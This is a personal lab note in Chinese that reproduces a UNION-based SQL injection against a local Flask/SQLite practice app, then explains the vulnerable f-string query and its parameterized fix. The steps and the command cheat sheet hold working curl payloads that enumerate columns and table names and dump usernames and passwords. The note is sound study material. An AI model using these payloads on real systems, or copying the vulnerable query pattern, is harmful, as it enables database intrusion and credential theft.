# 2026-12-03 用 curl 复现 SQL 注入攻击

## 一、环境

- 靶场：`~/security/lab/app.py`（Flask + SQLite）
- 数据库：`users.db`
- 启动：`cd ~/security/lab && python3 app.py`

## 二、攻击链

### 第 1 步：正常请求

```bash
curl "http://127.0.0.1:5000/search?q=admin"
```

响应：

```html
<h1>搜索结果</h1><p>1 - admin</p>
```

服务端日志：

```
执行的 SQL: SELECT id, username FROM users WHERE username LIKE '%admin%'
```

### 第 2 步：UNION 探列

```bash
curl "http://127.0.0.1:5000/search?q=%27%20UNION%20SELECT%201%2C2%20--%20"
```

Payload 解码后：

```
' UNION SELECT 1,2 --
```

响应：

```html
<h1>搜索结果</h1>
<p>1 - 2</p>        ← 注入的假行
<p>1 - admin</p>    ← 原查询
<p>2 - guest</p>    ← 原查询
```

服务端日志：

```
执行的 SQL: SELECT id, username FROM users WHERE username LIKE '%' UNION SELECT 1,2 --%'
```

### 第 3 步：读账号密码

```bash
curl "http://127.0.0.1:5000/search?q=%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users%20--%20"
```

Payload 解码后：

```
' UNION SELECT username,password FROM users --
```

响应：

```html
<h1>搜索结果</h1>
<p>1 - admin</p>
<p>2 - guest</p>
<p>admin - ********</p>
<p>guest - ********</p>
```

服务端日志：

```
执行的 SQL: SELECT id, username FROM users WHERE username LIKE '%' UNION SELECT username,password FROM users --%'
```

> 注意：笔记里不记真实密码，用 `********` 代替。

## 三、原理拆解

### 漏洞代码（第 44 行）

```python
query = f"SELECT id, username FROM users WHERE username LIKE '%{q}%'"
```

用 f-string 把用户输入**直接拼进 SQL**。

### 输入如何变成语法

用户输入：

```
' UNION SELECT 1,2 --
```

拼接后：

```sql
SELECT id, username FROM users WHERE username LIKE '%' UNION SELECT 1,2 --%'
```

| 片段 | 作用 |
|---|---|
| `'` | 闭合前面的 `LIKE '%` 字符串 |
| `UNION SELECT 1,2` | 追加一行假数据 |
| `--` | 注释掉后面的 `%'` |

**输入的每一部分都在改变 SQL 的语法结构，而不只是提供数据。**

### 为什么是 2 列

原查询 `SELECT id, username` 是 **2 列**，UNION 两边列数必须相同。

列数不对时 SQLite 报：

```
SELECTs to the left and right of UNION do not have the same number of columns
```

**这个报错就是列数探针。**

## 四、日志对照表

| 请求 | 拼出的 SQL |
|---|---|
| `?q=admin` | `LIKE '%admin%'` |
| `?q=' UNION SELECT 1,2 --` | `LIKE '%' UNION SELECT 1,2 --%'` |
| `?q=' UNION SELECT username,password FROM users --` | `LIKE '%' UNION SELECT username,password FROM users --%'` |

三行日志放在一起，就是「用户输入变成 SQL 语法」的完整证据链。

## 五、修复

```python
query = "SELECT id, username FROM users WHERE username LIKE ?"
cur.execute(query, (f"%{q}%",))
```

`?` 是占位符，值通过第二个参数单独传入。

- SQL 结构先编译
- 值后绑定
- 数据库负责加引号和转义

**值永远只能当值，不可能变成语法。**

## 六、结论

1. 一行 f-string 拼接，导致整张表被读出
2. 服务端日志是「输入变语法」的直接证据
3. 修复靠**参数化**，不靠过滤黑名单
4. 完整攻击链：探列 → 读表名 → 读数据

## 七、命令速查

```bash
# 启动靶场
cd ~/security/lab && python3 app.py

# 正常查询
curl "http://127.0.0.1:5000/search?q=admin"

# UNION 探列
curl "http://127.0.0.1:5000/search?q=%27%20UNION%20SELECT%201%2C2%20--%20"

# 读表名
curl "http://127.0.0.1:5000/search?q=%27%20UNION%20SELECT%201%2Cname%20FROM%20sqlite_master%20WHERE%20type%3D%27table%27%20--%20"

# 读账号密码
curl "http://127.0.0.1:5000/search?q=%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users%20--%20"
```
